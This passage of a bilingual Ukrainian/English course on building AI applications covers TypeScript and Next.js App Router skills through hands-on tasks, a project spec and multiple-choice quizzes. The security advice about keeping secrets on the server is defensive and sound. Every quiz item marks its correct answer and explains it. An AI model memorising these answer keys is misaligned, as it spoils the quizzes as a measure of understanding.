why.uk: За замовчуванням `z.object` прибирає невідомі ключі з результату, тож одрук не дає помилки. `z.strictObject` (або `.strict()`) відхиляє зайві ключі, і помилку можна повернути моделі; запасне читання `filter` лише ховає проблему до наступного одруку.
why.en: By default `z.object` strips unknown keys from the result, so a typo raises no error. `z.strictObject` (or `.strict()`) rejects extra keys, and the error can go back to the model; reading `filter` as a fallback only hides the problem until the next typo.

#### 8

uk: Виклик моделі має зупинятися або на «Стоп» (через `controller`), або через 30 с. Зараз код робить `setTimeout(() => controller.abort(), 30_000)`, і UI в обох випадках показує «Зупинено вами». Як краще?
en: A model call must stop either on "Stop" (through `controller`) or after 30 s. Now the code does `setTimeout(() => controller.abort(), 30_000)`, and the UI shows "Stopped by you" in both cases. What is better?

- [ ] uk: Передати масив `signal: [controller.signal, timeoutSignal]`, і `fetch` сам їх обʼєднає
  en: Pass an array `signal: [controller.signal, timeoutSignal]`, and `fetch` merges them itself
- [ ] uk: Обгорнути `fetch` у `Promise.race` з таймером, бо так запит теж зупиниться через 30 с
  en: Wrap `fetch` in `Promise.race` with a timer, since the request then also stops after 30 s
- [ ] uk: Прибрати таймер, бо `fetch` у Node.js сам відхиляється з `TimeoutError` через 30 с
  en: Drop the timer, since `fetch` in Node.js rejects with a `TimeoutError` after 30 s by itself
- [x] uk: `AbortSignal.any([controller.signal, AbortSignal.timeout(30_000)])` і перевірка `error.name`
  en: `AbortSignal.any([controller.signal, AbortSignal.timeout(30_000)])` and a check of `error.name`

why.uk: `AbortSignal.timeout` скасовує з `TimeoutError`, а `controller.abort()` — з `AbortError`, і `AbortSignal.any` передає причину того signal, що спрацював першим. `Promise.race` лише перестає чекати, а запит працює далі й витрачає токени.
why.en: `AbortSignal.timeout` aborts with a `TimeoutError`, while `controller.abort()` aborts with an `AbortError`, and `AbortSignal.any` carries the reason of whichever signal fires first. `Promise.race` only stops waiting, while the request keeps running and spending tokens.

#### 9

uk: У клієнті є `async function callTool<T>(name: string): Promise<T> { return (await fetch(...)).json() }`, і всі пишуть `callTool<SearchResult>('search')`. У чому проблема такого generic?
en: A client has `async function callTool<T>(name: string): Promise<T> { return (await fetch(...)).json() }`, and everyone writes `callTool<SearchResult>('search')`. What is the problem with this generic?

- [ ] uk: Generic-функції не можуть бути async, тож `T` губиться після `await`
  en: Generic functions cannot be async, so `T` is lost after the `await`
- [x] uk: `T` є лише в типі результату, тож це прихований `as` без перевірки
  en: `T` is only in the return type, so it is a hidden `as` with no check
- [ ] uk: Явний аргумент типу помітно сповільнює компіляцію на великих проєктах
  en: An explicit type argument noticeably slows down compilation on large projects
- [ ] uk: `json()` повертає `string`, тож `T` завжди буде рядком
  en: `json()` returns a `string`, so `T` will always be a string

why.uk: Компілятор не може вивести чи перевірити `T`, він просто вірить викликачу. Краще приймати Zod-схему параметром і виводити тип з неї, тоді тип і перевірка збігаються.
why.en: The compiler cannot infer or check `T`; it simply trusts the caller. Better to take a Zod schema as a parameter and infer the type from it, so the type and the check match.

#### 10

uk: Batch-скрипт робить `await Promise.all(docs.map(d => embed(d)))` для 5 000 документів. Провайдер починає повертати 429, а процесу бракує памʼяті. Що змінити?
en: A batch script does `await Promise.all(docs.map(d => embed(d)))` for 5,000 documents. The provider starts returning 429, and the process runs short of memory. What do you change?

- [ ] uk: Замінити `Promise.all` на `Promise.allSettled`, і помилки 429 від провайдера зникнуть
  en: Replace `Promise.all` with `Promise.allSettled`, and the 429 errors from the provider go away
- [ ] uk: Обробляти документи строго по одному через `for...of` з `await` на кожному
  en: Process the documents strictly one at a time with `for...of` and an `await` on each
- [ ] uk: Перенести виклики у `worker_threads`, щоб кожен запит мав окремий потік
  en: Move the calls into `worker_threads` so each request gets its own thread
- [x] uk: Обмежити паралельність пулом (напр. `p-limit`) і додати backoff на 429
  en: Cap concurrency with a pool (e.g. `p-limit`) and add backoff on 429

why.uk: `map` одразу запускає всі 5 000 запитів, і їх не стримує жоден ліміт. Пул тримає кілька запитів у польоті, а `allSettled` чи окремі потоки кількість одночасних запитів не зменшують.
why.en: `map` starts all 5,000 requests at once with nothing holding them back. A pool keeps a few requests in flight, while `allSettled` or extra threads do not reduce the number of concurrent requests.

## Skill: nextjs

uk: Next.js App Router
en: Next.js App Router
requires: typescript

### Description

uk: Next.js як фреймворк для AI-застосунків: App Router з layouts і routing через папки, Server Components за замовчуванням і Client Components через `'use client'`, межа між ними та які props можуть її перетнути. Завантаження даних у Server Components, Server Actions для змін, Route Handlers для API та streaming-відповідей, streaming UI через `loading.tsx` і Suspense, обробка помилок через `error.tsx`, caching і revalidation. Основи React: компоненти й props, стан через `useState`/`useEffect`, рендер і повторний рендер, `key` у списках, controlled inputs. Секрети лише на сервері (пакет `server-only`, а префікс `NEXT_PUBLIC_` відкриває змінну браузеру), автентифікація з перевіркою доступу в кожній дії (proxy, `proxy.ts`, до Next.js 16 називався middleware, не є межею безпеки), timeouts для довгих LLM-викликів і деплой через Docker з `output: 'standalone'` або на Vercel.
en: Next.js as a framework for AI applications: the App Router with layouts and folder-based routing, Server Components by default and Client Components through `'use client'`, the boundary between them and which props may cross it. Data loading in Server Components, Server Actions for mutations, Route Handlers for APIs and streaming responses, streaming UI with `loading.tsx` and Suspense, error handling with `error.tsx`, caching and revalidation. React fundamentals: components and props, state with `useState`/`useEffect`, rendering and re-rendering, `key` in lists, controlled inputs. Secrets stay on the server (the `server-only` package, while the `NEXT_PUBLIC_` prefix exposes a variable to the browser), authentication with an access check in every action (the proxy, `proxy.ts`, called middleware before Next.js 16, is not a security boundary), timeouts for long LLM calls and deployment with Docker and `output: 'standalone'` or on Vercel.

### Sources

- [Next.js documentation](https://nextjs.org/docs)
- [Next.js: Server and Client Components](https://nextjs.org/docs/app/getting-started/server-and-client-components)
- [Next.js: Route Handlers](https://nextjs.org/docs/app/api-reference/file-conventions/route)
- [Next.js: Authentication](https://nextjs.org/docs/app/guides/authentication)
- [React: Server Components](https://react.dev/reference/rsc/server-components)
- [React: Server Functions](https://react.dev/reference/rsc/server-functions)

### Tasks

- uk: Створити застосунок через `create-next-app` з TypeScript і App Router: спільний layout з навігацією, дві сторінки та динамічний route `app/chats/[id]/page.tsx`.
  en: Create an app with `create-next-app` using TypeScript and the App Router: a shared layout with navigation, two pages and a dynamic route `app/chats/[id]/page.tsx`.
- uk: У застосунку з Task 1 написати клієнтський компонент `ChatInput` з controlled input і `useState`, рендерити список повідомлень через `map` з `key={message.id}`, спершу додати `useEffect`, що копіює `messages` у стан `filteredMessages`, потім замінити його обчисленим значенням і показати в консолі, що кількість рендерів на одне повідомлення зменшилась.
  en: In the Task 1 app, write a `ChatInput` client component with a controlled input and `useState`, and render the message list with `map` using `key={message.id}`. First add a `useEffect` that copies `messages` into a `filteredMessages` state, then replace it with a derived value, and show in the console that the render count per message dropped.
- uk: Створити в PostgreSQL таблицю `conversations(id, title, created_at)` з 10 рядками, завантажити список у Server Component через `pg` у файлі з `import 'server-only'`, додати `loading.tsx` і `error.tsx` (перевірити, вимкнувши базу) і після `next build` переконатися через `grep -rE "pg-protocol|pg-pool|pg-connection-string" .next/static`, що драйвера немає (вивід порожній).
  en: Create a PostgreSQL table `conversations(id, title, created_at)` with 10 rows, load the list in a Server Component via `pg` in a file with `import 'server-only'`, and add `loading.tsx` and `error.tsx` (test the latter by stopping the database). After `next build`, confirm with `grep -rE "pg-protocol|pg-pool|pg-connection-string" .next/static` that the driver isn't there (no output expected).
- uk: Написати Server Action, що створює розмову: читає сесію через функцію-заглушку `getSession()` (справжня auth — у Task 6) і повертає помилку без неї, валідує `title` через Zod (1-100 символів, помилка показується у формі) і оновлює список через `revalidatePath('/chats')`.
  en: Write a Server Action that creates a conversation. It reads the session through a stub `getSession()` (real auth comes in Task 6) and returns an error without one, validates `title` with Zod (1-100 chars, with the error shown in the form), and refreshes the list with `revalidatePath('/chats')`.
- uk: Написати Route Handler `app/api/chat/route.ts`, що стрімить відповідь моделі через `ReadableStream`, і перевірити пошуком у `.next/static`, що API-ключа немає в браузерних файлах. (Платний API, < $0.01.)
  en: Write a Route Handler `app/api/chat/route.ts` that streams a model response through a `ReadableStream`, and check by searching `.next/static` that the API key is not in the browser files. (Paid API, < $0.01.)
- uk: Підключити Auth.js (GitHub або credentials provider), замінити `getSession()` з Task 4 на справжню сесію і перевіряти її в кожній сторінці, Server Action і Route Handler; з вимкненим `proxy.ts` запит `curl` без cookie до `/api/chat` повертає 401, а виклик action — помилку.
  en: Add Auth.js (GitHub or a credentials provider), replace the Task 4 `getSession()` with the real session, and check it in every page, Server Action and Route Handler. With `proxy.ts` disabled, a `curl` to `/api/chat` without a cookie returns 401 and calling the action returns an error.
- uk: Зібрати два образи: наївний (`node:22`, `COPY . .`, `pnpm install`, `next build`, `next start`) і multi-stage з `output: 'standalone'` на `node:22-alpine`; записати розміри з `docker images` і запустити standalone-образ з `-e DATABASE_URL -e ANTHROPIC_API_KEY`, переконавшись, що секретів немає в `docker history`.
  en: Build two images: a naive one (`node:22`, `COPY . .`, `pnpm install`, `next build`, `next start`) and a multi-stage `output: 'standalone'` one on `node:22-alpine`. Record both sizes from `docker images`, then run the standalone image with `-e DATABASE_URL -e ANTHROPIC_API_KEY` and confirm the secrets are not in `docker history`.

### Project

uk: Веб-застосунок для роботи з документами на Next.js для PDF, Markdown і TXT до 5 MB з двома seed-користувачами: (1) сторінки списку, завантаження й перегляду, де Server Components читають з PostgreSQL, а повільні блоки стрімляться через Suspense з `loading.tsx` і `error.tsx`; (2) зміни (завантаження, видалення) лише через Server Actions з валідацією Zod і `revalidatePath`; (3) автентифікація через Auth.js і доступ лише до власних документів, перевірені в кожній дії та в Route Handler завантаження файлу й покриті тестами (без сесії — 401, чужий документ — 404); (4) секрети тільки на сервері (`server-only`, жодного секрету з `NEXT_PUBLIC_`), Docker-образ з `output: 'standalone'` і E2E-тест Playwright у CI для сценарію «вхід → завантаження → документ у списку → перегляд → видалення».
en: A document management web app on Next.js for PDF, Markdown and TXT files up to 5 MB with two seeded users: (1) list, upload and view pages where Server Components read from PostgreSQL and slow blocks stream through Suspense with `loading.tsx` and `error.tsx`; (2) mutations (upload, delete) only through Server Actions with Zod validation and `revalidatePath`; (3) authentication with Auth.js and access to one's own documents only, checked in every action and in the file-download Route Handler and covered by tests (no session gives 401, another user's document gives 404); (4) secrets only on the server (`server-only`, no secret behind `NEXT_PUBLIC_`), a Docker image with `output: 'standalone'`, and a Playwright E2E test in CI of the flow sign in → upload → see it in the list → open → delete.

### Quiz: basic

#### 1

uk: Де за замовчуванням виконується компонент у папці `app/` без директиви `'use client'`?
en: Where does a component in the `app/` folder without a `'use client'` directive run by default?

- [x] uk: На сервері, як Server Component
  en: On the server, as a Server Component
- [ ] uk: Лише в браузері, після hydration
  en: Only in the browser, after hydration
- [ ] uk: На edge, ближче до користувача
  en: On the edge, closer to the user
- [ ] uk: Під час збірки, лише один раз
  en: At build time, only once

why.uk: В App Router компоненти за замовчуванням серверні: вони можуть читати базу й секрети, а їхній код не потрапляє в браузер. `'use client'` позначає межу, з якої починаються клієнтські компоненти.
why.en: In the App Router components are server components by default: they can read the database and secrets, and their code is not shipped to the browser. `'use client'` marks the boundary where client components start.

#### 2

uk: Ключ моделі поклали в змінну `NEXT_PUBLIC_OPENAI_API_KEY`. Що відбудеться?
en: The model key was put into a `NEXT_PUBLIC_OPENAI_API_KEY` variable. What happens?

- [ ] uk: Next.js зашифрує ключ під час збірки й розшифрує його лише в браузері користувача
  en: Next.js encrypts the key at build time and decrypts it only in the user's browser
- [x] uk: Значення вбудується в JavaScript-bundle, і ключ побачить будь-хто
  en: The value is inlined into the JavaScript bundle, and anyone can see the key
- [ ] uk: Ключ буде доступний лише Server Components
  en: The key is available only to Server Components
- [ ] uk: Збірка впаде, бо ключі заборонено так називати
  en: The build fails because keys may not be named this way

why.uk: Префікс `NEXT_PUBLIC_` означає, що значення підставляється в клієнтський код під час збірки. Секрети мають бути без префікса й використовуватися лише в серверному коді.
why.en: The `NEXT_PUBLIC_` prefix means the value is substituted into client code at build time. Secrets must have no prefix and be used only in server code.

#### 3

uk: Компонент використовує `useState` і обробник `onClick`. Що потрібно?
en: A component uses `useState` and an `onClick` handler. What does it need?

- [ ] uk: Зробити його `async` і викликати `await` усередині
  en: Make it `async` and call `await` inside it
- [ ] uk: Перенести його в Route Handler
  en: Move it into a Route Handler
- [x] uk: Позначити файл директивою `'use client'`
  en: Mark the file with the `'use client'` directive
- [ ] uk: Додати `export const dynamic = 'force-static'`
  en: Add `export const dynamic = 'force-static'`

why.uk: Стан і обробники подій працюють лише в браузері, тож компонент має бути клієнтським. Решту сторінки краще лишити серверною й передати клієнтському компоненту дані через props.
why.en: State and event handlers work only in the browser, so the component must be a client component. The rest of the page is better kept on the server, passing data to the client component through props.

#### 4

uk: Де в Next.js розмістити endpoint, що стрімить відповідь моделі для чату в браузері?
en: Where in Next.js do you put an endpoint that streams a model response for a chat in the browser?

- [x] uk: У Route Handler, що повертає `Response` з потоком
  en: In a Route Handler that returns a `Response` with a stream
- [ ] uk: У `layout.tsx`, щоб потік жив між переходами сторінок
  en: In `layout.tsx`, so the stream stays alive across page navigations
- [ ] uk: У `next.config` через секцію `rewrites`
  en: In `next.config` through the `rewrites` section
- [ ] uk: У `loading.tsx`, бо він показується під час очікування
  en: In `loading.tsx`, because it shows while waiting

why.uk: Route Handler — це звичайний HTTP-endpoint з Web `Request` і `Response`, тож він може повернути `ReadableStream`. Саме так працюють streaming-чати, зокрема з AI SDK.
why.en: A Route Handler is a plain HTTP endpoint with a Web `Request` and `Response`, so it can return a `ReadableStream`. This is how streaming chats work, including with the AI SDK.

#### 5

uk: Що дає файл `loading.tsx` у сегменті route?
en: What does a `loading.tsx` file in a route segment give you?

- [ ] uk: Кешує дані сегмента на 60 секунд
  en: Caches the segment's data for 60 seconds
- [ ] uk: Заздалегідь завантажує сторінку, коли курсор наводять на посилання
  en: Preloads the next page in advance when the user hovers over a link
- [ ] uk: Показує прогрес збірки під час `next build`
  en: Shows build progress during `next build`
- [x] uk: Миттєво показує fallback, поки дані сегмента завантажуються
  en: Shows a fallback instantly while the segment's data loads

why.uk: `loading.tsx` обгортає сегмент у Suspense boundary. Користувач одразу бачить layout і fallback, а вміст підставляється, щойно повільний запит завершиться.
why.en: `loading.tsx` wraps the segment in a Suspense boundary. The user sees the layout and the fallback right away, and the content streams in as soon as the slow request finishes.

#### 6

uk: Server Action викликається лише з форми на захищеній сторінці. Чи потрібно в ній перевіряти сесію й валідувати вхід?
en: A Server Action is called only from a form on a protected page. Does it need to check the session and validate input?

- [ ] uk: Ні, бо до дії можна дістатися лише через цю сторінку
  en: No, because the action can only be reached through that page
- [x] uk: Так, бо Server Action — це публічний POST-endpoint
  en: Yes, because a Server Action is a public POST endpoint
- [ ] uk: Ні, бо Next.js сам перевіряє типи аргументів у runtime
  en: No, because Next.js checks argument types at runtime itself
- [ ] uk: Лише сесію, бо вхід уже перевірено в браузері
  en: Only the session, since input was already checked in the browser

why.uk: Next.js створює для кожної дії HTTP-endpoint, і його можна викликати напряму поза сторінкою. TypeScript-типи в runtime не перевіряються, тому авторизацію й валідацію (наприклад, Zod) роблять у самій дії.
why.en: Next.js creates an HTTP endpoint for every action, and it can be called directly outside the page. TypeScript types are not checked at runtime, so authorisation and validation (for example, with Zod) happen inside the action itself.

#### 7

uk: Список повідомлень рендериться через `messages.map(...)`, і елементи можуть додаватися на початок та видалятися. Що краще використати як `key`?
en: A message list is rendered with `messages.map(...)`, and items can be added at the start and removed. What is best to use as the `key`?

- [ ] uk: Індекс елемента в масиві
  en: The item's index in the array
- [ ] uk: `Math.random()`, щоб ключі точно не збігалися
  en: `Math.random()`, so the keys never collide
- [x] uk: Стабільний унікальний id повідомлення
  en: A stable unique message id
- [ ] uk: `key` не потрібен, бо React порівнює елементи за вмістом
  en: No `key` is needed, because React compares items by content

why.uk: React за `key` розуміє, який елемент є тим самим між рендерами, і зберігає його стан. З індексом після вставки на початок стан (наприклад, введений текст) переїде до іншого елемента, а випадковий ключ щоразу перестворює всі елементи.
why.en: React uses `key` to tell which element is the same between renders and preserves its state. With an index, after an insertion at the start the state (for example, typed text) moves to a different element, and a random key recreates every element on each render.

#### 8

uk: Ви додали `app/chat/error.tsx` як звичайний компонент без директив, і збірка вимагає змін. Що не так?
en: You added `app/chat/error.tsx` as a plain component without directives, and the build asks for changes. What is wrong?

- [ ] uk: `error.tsx` має бути async Server Component, щоб читати помилку з бази
  en: `error.tsx` must be an async Server Component so it can read the error from the database
- [ ] uk: `error.tsx` дозволено лише в корені `app/`, а не в сегментах
  en: `error.tsx` is allowed only at the root of `app/`, not in segments
- [x] uk: `error.tsx` має бути Client Component з директивою `'use client'`
  en: `error.tsx` must be a Client Component with the `'use client'` directive
- [ ] uk: `error.tsx` має експортувати функцію `GET`, як Route Handler
  en: `error.tsx` must export a `GET` function, like a Route Handler

why.uk: Error boundary в React працює на клієнті й отримує функцію для повторної спроби, тож `error.tsx` завжди Client Component.
why.en: A React error boundary works on the client and receives a function for retrying, so `error.tsx` is always a Client Component.

#### 9

uk: Client Component `ChatShell` (з `'use client'`) імпортує й рендерить Server Component `ConversationList`, що читає з бази. Що станеться і як правильно?
en: A Client Component `ChatShell` (with `'use client'`) imports and renders a Server Component `ConversationList` that reads from the database. What happens, and what is right?

- [ ] uk: Усе працює: Next.js сам виконає імпортований компонент на сервері, а не в браузері
  en: Everything works: Next.js runs the imported component on the server, not in the browser
- [x] uk: Імпорт робить його клієнтським; передайте його в `ChatShell` через `children`
  en: The import makes it a client component; pass it to `ChatShell` as `children`
- [ ] uk: Треба додати `'use server'` на початок файлу `ConversationList`, і він лишиться серверним
  en: Add `'use server'` at the top of the `ConversationList` file, and it stays on the server
- [ ] uk: Треба обгорнути `ConversationList` у `Suspense` всередині `ChatShell`
  en: Wrap `ConversationList` in `Suspense` inside `ChatShell`

why.uk: Усе, що імпортує файл з `'use client'`, потрапляє в клієнтський bundle. Якщо Server Component рендерить батько-сервер і передає як `children`, він лишається на сервері. `'use server'` позначає Server Functions, а не компоненти.
why.en: Everything a `'use client'` file imports goes into the client bundle. If a server parent renders the Server Component and passes it as `children`, it stays on the server. `'use server'` marks Server Functions, not components.

#### 10

uk: Файл `lib/llm.ts` читає `process.env.ANTHROPIC_API_KEY` і починається з `import 'server-only'`. Що станеться, якщо Client Component імпортує цей файл?
en: The file `lib/llm.ts` reads `process.env.ANTHROPIC_API_KEY` and starts with `import 'server-only'`. What happens if a Client Component imports this file?

- [ ] uk: Ключ потрапить у bundle, але Next.js його зашифрує
  en: The key goes into the bundle, but Next.js encrypts it first
- [ ] uk: Модуль завантажиться, але `process.env` у браузері буде порожнім
  en: The module loads, but `process.env` is simply empty in the browser
- [ ] uk: Next.js автоматично перетворить виклики модуля на Server Actions
  en: Next.js automatically turns the module's calls into Server Actions
- [x] uk: Збірка впаде з помилкою, і модуль не потрапить на клієнт
  en: The build fails with an error, and the module never reaches the client

why.uk: `server-only` перетворює випадковий імпорт серверного коду на помилку збірки. Без нього змінна без `NEXT_PUBLIC_` у браузері була б `undefined`, а помилка проявилася б лише в runtime.
why.en: `server-only` turns an accidental import of server code into a build error. Without it a variable lacking `NEXT_PUBLIC_` would be `undefined` in the browser, and the problem would only show up at runtime.

#### 11

uk: Docker-образ зібрали один раз з `NEXT_PUBLIC_API_URL=https://staging.example.com`, а в production запустили з іншим значенням цієї змінної. Що побачить браузер?
en: A Docker image was built once with `NEXT_PUBLIC_API_URL=https://staging.example.com`, and in production it runs with a different value of that variable. What does the browser see?

- [x] uk: Staging-адресу, бо значення вбудовано в JavaScript під час `next build`
  en: The staging address, because `next build` inlined the value into the JavaScript
- [ ] uk: Production-адресу, бо Next.js читає змінні під час старту контейнера
  en: The production address, because Next.js reads variables when the container starts
- [ ] uk: `undefined`, бо змінні з префіксом доступні лише під час збірки
  en: `undefined`, because prefixed variables are available only during the build
- [ ] uk: Помилку старту, бо значення змінної не збігається з тим, що було під час збірки
  en: A startup error, because the value does not match the one used at build time

why.uk: `next build` замінює `process.env.NEXT_PUBLIC_*` на рядки в клієнтському коді. Щоб один образ працював у різних середовищах, публічні значення віддають з сервера в runtime.
why.en: `next build` replaces `process.env.NEXT_PUBLIC_*` with literal strings in client code. For one image to work across environments, public values are served from the server at runtime.

#### 12

uk: Server Action створює розмову в базі, але сторінка `/chats` після цього показує старий список. Чого бракує?
en: A Server Action creates a conversation in the database, but the `/chats` page still shows the old list afterwards. What is missing?

- [ ] uk: Директиви `'use client'` у файлі з Server Action
  en: A `'use client'` directive in the Server Action's file
- [ ] uk: Виклику `router.push('/chats')` на сервері всередині дії
  en: A call to `router.push('/chats')` on the server inside the action
- [x] uk: Інвалідації кешу в дії, напр. `revalidatePath('/chats')`
  en: Cache invalidation in the action, e.g. `revalidatePath('/chats')`
- [ ] uk: Повернення всього списку розмов як результату дії
  en: Returning the whole conversation list as the action result

why.uk: Після зміни даних треба сказати Next.js, які закешовані дані застаріли. `revalidatePath` чи `updateTag` у дії оновлюють кеш, і відповідь дії одразу несе новий UI.
why.en: After changing data you have to tell Next.js which cached data is stale. `revalidatePath` or `updateTag` in the action refresh the cache, and the action's response carries the new UI right away.

#### 13

uk: Компонент отримує prop `messages` і має `useEffect(() => setCount(messages.length), [messages])`, щоб показати кількість. Що краще?
en: A component receives a `messages` prop and has `useEffect(() => setCount(messages.length), [messages])` to show the count. What is better?

- [ ] uk: Додати `count` у масив залежностей, щоб ефект був повним
  en: Add `count` to the dependency array so the effect is complete
- [ ] uk: Замінити `useEffect` на `useLayoutEffect`, щоб не було мерехтіння
  en: Replace `useEffect` with `useLayoutEffect` to avoid flicker
- [ ] uk: Зберігати `messages` у `useRef`, щоб уникнути повторного рендеру
  en: Store `messages` in `useRef` to avoid a re-render
- [x] uk: Обчислювати під час рендеру: `const count = messages.length`
  en: Compute it during render: `const count = messages.length`

why.uk: Похідне значення не потребує окремого стану. Ефект дає зайвий рендер зі старим значенням, а потім ще один з новим.
why.en: A derived value does not need its own state. The effect causes an extra render with the stale value and then another with the new one.

#### 14

uk: У полі вводу написано `<input value={text} />` без `onChange`. Що побачить користувач?
en: An input is written as `<input value={text} />` without `onChange`. What does the user see?

- [ ] uk: Поле працює, а стан `text` оновлюється автоматично
  en: The field works, and the `text` state updates automatically
- [x] uk: Поле не реагує на введення, бо `value` фіксує React
  en: The field ignores typing, because React pins its `value`
- [ ] uk: Поле стає некерованим і саме зберігає введене
  en: The field becomes uncontrolled and keeps the input itself
- [ ] uk: Поле очищується після кожного натиску клавіші
  en: The field clears after every key press

why.uk: Controlled input показує лише значення зі стану. Без `onChange`, що викликає `setText`, стан не змінюється, тож введене одразу відкочується, а React попереджає в консолі.
why.en: A controlled input shows only the value from state. Without an `onChange` that calls `setText`, the state never changes, so typing is rolled back at once, and React warns in the console.

#### 15

uk: Сторінка `app/chats/[id]/page.tsx` у сучасному Next.js читає `params.id` напряму й отримує не те, що очікувалося. Як правильно?
en: The page `app/chats/[id]/page.tsx` in current Next.js reads `params.id` directly and does not get what it expects. What is right?

- [ ] uk: Читати `id` з `window.location`, бо `params` доступні лише на клієнті
  en: Read `id` from `window.location`, because `params` are only available on the client
- [ ] uk: Перейменувати папку на `[[id]]`, щоб `params` став синхронним
  en: Rename the folder to `[[id]]` so `params` becomes synchronous
- [x] uk: `params` — це Promise, тож потрібно `const { id } = await params`
  en: `params` is a Promise, so you need `const { id } = await params`
- [ ] uk: Додати `export const dynamic = 'force-static'`, щоб `params` заповнився
  en: Add `export const dynamic = 'force-static'` so `params` gets filled

why.uk: Починаючи з Next.js 15 `params` і `searchParams` передаються як Promise, а з 16 синхронний доступ прибрано. Їх читають через `await` у Server Component або `use()` у Client Component.
why.en: Since Next.js 15 `params` and `searchParams` are passed as a Promise, and Next.js 16 removed synchronous access. You read them with `await` in a Server Component or `use()` in a Client Component.

### Quiz: advanced

#### 1

uk: Server Component передає в Client Component як prop екземпляр класу `LLMClient` з методами. Що станеться і як правильно?
en: A Server Component passes an `LLMClient` class instance with methods to a Client Component as a prop. What happens, and what is right?

- [ ] uk: Все працює, а методи виконуються на сервері через RPC
  en: It works, and the methods run on the server over RPC
- [ ] uk: Все працює, але клієнт отримає копію з методами в bundle
  en: It works, but the client gets a copy with its methods in the bundle
- [x] uk: Помилка: props мають бути серіалізовними; передати дані або Server Action
  en: An error: props must be serialisable; pass data or a Server Action
- [ ] uk: Помилка лише в dev-режимі, а в production prop стане `undefined` мовчки
  en: An error only in dev mode, while in production the prop silently becomes `undefined`

why.uk: Межа між серверними й клієнтськими компонентами — це мережева межа: props серіалізуються. Класи з методами й функції її не перетинають, окрім Server Actions, які передаються як посилання на серверний endpoint.
why.en: The boundary between server and client components is a network boundary: props are serialised. Classes with methods and functions do not cross it, except Server Actions, which are passed as references to a server endpoint.

#### 2

uk: Доступ до `/admin` перевіряється лише в proxy (`proxy.ts`, до Next.js 16 — middleware) за matcher. Чому цього мало?
en: Access to `/admin` is checked only in the proxy (`proxy.ts`, called middleware before Next.js 16) through a matcher. Why is this not enough?

- [ ] uk: Proxy виконується лише при першому завантаженні сторінки
  en: The proxy runs only on the first page load
- [ ] uk: Proxy не має доступу до cookies, тож не бачить сесії
  en: The proxy cannot read cookies, so it cannot see the session
- [ ] uk: Proxy виконується вже після рендеру сторінки на сервері, тож захищені дані вже віддано клієнту
  en: The proxy runs only after the page renders on the server, so the protected data is already sent to the client
- [x] uk: Server Actions і Route Handlers можна викликати напряму, а matcher легко щось пропускає
  en: Server Actions and Route Handlers can be called directly, and a matcher easily misses something

why.uk: Proxy (раніше middleware) зручний для швидких редиректів, але не є межею безпеки: шлях може не потрапити в matcher, а були й вразливості з його обходом. Перевірку доступу дублюють у шарі доступу до даних, у кожній дії та handler.
why.en: The proxy (formerly middleware) is handy for quick redirects but is not a security boundary: a path may not match, and there have been vulnerabilities that bypass it. The access check is repeated in the data access layer, in every action and handler.

#### 3

uk: Route Handler зі streaming-відповіддю моделі на serverless-хостингу іноді обривається приблизно на 60-й секунді, хоча модель ще генерує. Що з цього випливає?
en: A Route Handler streaming a model response on serverless hosting sometimes gets cut off at about 60 seconds while the model is still generating. What follows from this?

- [ ] uk: Streaming-відповідь не рахується в ліміт часу функції, тож причина в нестабільній мережі користувача
  en: A streaming response does not count toward the function's time limit, so the cause is the user's unstable network
- [ ] uk: Ліміт задає `max_tokens` провайдера, тож його треба збільшити
  en: The limit comes from the provider's `max_tokens`, so it must be raised
- [x] uk: Функція має ліміт часу виконання; його піднімають через `maxDuration` у межах плану хостингу
  en: The function has an execution time limit; raise it with `maxDuration` within the hosting plan's maximum
- [ ] uk: Ліміт діє лише на Server Components, а Route Handlers його не мають
  en: The limit applies only to Server Components, while Route Handlers have none

why.uk: Serverless-функція живе обмежений час навіть тоді, коли вона стрімить: після ліміту зʼєднання закривається. У Route Handler експортують `export const maxDuration = …`, але верхня межа залежить від плану й платформи. Якщо задача довша за неї, потрібна фонова задача (див. інтеграцію з Python-бекендом).
why.en: A serverless function lives for a limited time even while it streams: after the limit the connection is closed. In a Route Handler you export `export const maxDuration = …`, but the upper bound depends on the plan and platform. If the job takes longer than that, you need a background job (see the Python backend integration).

#### 4

uk: Server Component послідовно робить три `await`: профіль, розмови й ліміти. Запити незалежні, сторінка відкривається 1,5 с. Що зробити?
en: A Server Component makes three sequential `await`s: the profile, conversations and limits. The queries are independent, and the page takes 1.5 s to open. What do you do?

- [ ] uk: Перенести всі три запити в `useEffect` у Client Component
  en: Move all three queries into `useEffect` in a Client Component
- [ ] uk: Обʼєднати таблиці, щоб робити один запит до бази
  en: Merge the tables so there is one database query
- [ ] uk: Додати `loading.tsx`, бо Next.js тоді сам запускає всі `await` сегмента паралельно
  en: Add `loading.tsx`, because Next.js then runs all of the segment's `await`s in parallel itself
- [x] uk: Запустити запити паралельно або винести повільні блоки в окремі Suspense boundaries
  en: Start the queries in parallel or move slow blocks into separate Suspense boundaries

why.uk: Послідовні `await` створюють waterfall: час складається. `Promise.all` запускає незалежні запити разом, а окремі Suspense boundaries дають показати швидкі частини сторінки, не чекаючи повільних.
why.en: Sequential `await`s create a waterfall: the times add up. `Promise.all` starts independent queries together, and separate Suspense boundaries let fast parts of the page show without waiting for slow ones.

#### 5

uk: Чат на клієнті викликає Server Action, що повертає відповідь моделі, і паралельно через `Promise.all` ще дві дії для підказок. Підказки зʼявляються лише після відповіді. Чому, і що краще?
en: A chat on the client calls a Server Action that returns the model response, and in parallel two more actions for suggestions via `Promise.all`. The suggestions show up only after the response. Why, and what is better?

- [ ] uk: Сервер ставить Server Actions у глобальну чергу; треба збільшити кількість воркерів
  en: The server puts Server Actions in a global queue; increase the number of server workers
- [ ] uk: `Promise.all` не працює з Server Actions; треба викликати їх через `setTimeout`
  en: `Promise.all` does not work with Server Actions; call them through `setTimeout`
- [x] uk: Клієнт відправляє дії по одній; читання й стрімінг краще робити через Route Handler
  en: The client sends actions one at a time; use a Route Handler for reads and streaming
- [ ] uk: Server Actions кешуються, тож друга й третя чекають на кеш першої
  en: Server Actions are cached, so the second and third wait for the first one's cache

why.uk: Next.js на клієнті відправляє Server Actions послідовно, щоб UI відповідав результату кожної дії. Server Actions призначені для змін, а для паралельних читань і стрімінгу є Route Handlers.
why.en: Next.js dispatches Server Actions sequentially on the client so the UI matches each action's result. Server Actions are meant for mutations; Route Handlers are for parallel reads and streaming.

#### 6

uk: Після перейменування розмови Server Action викликає `revalidateTag('conversations', 'max')`, і користувач ще якийсь час бачить стару назву. Що змінити?
en: After a conversation is renamed, the Server Action calls `revalidateTag('conversations', 'max')`, and the user still sees the old name for a while. What do you change?

- [x] uk: Викликати `updateTag('conversations')`, щоб тег застарів одразу
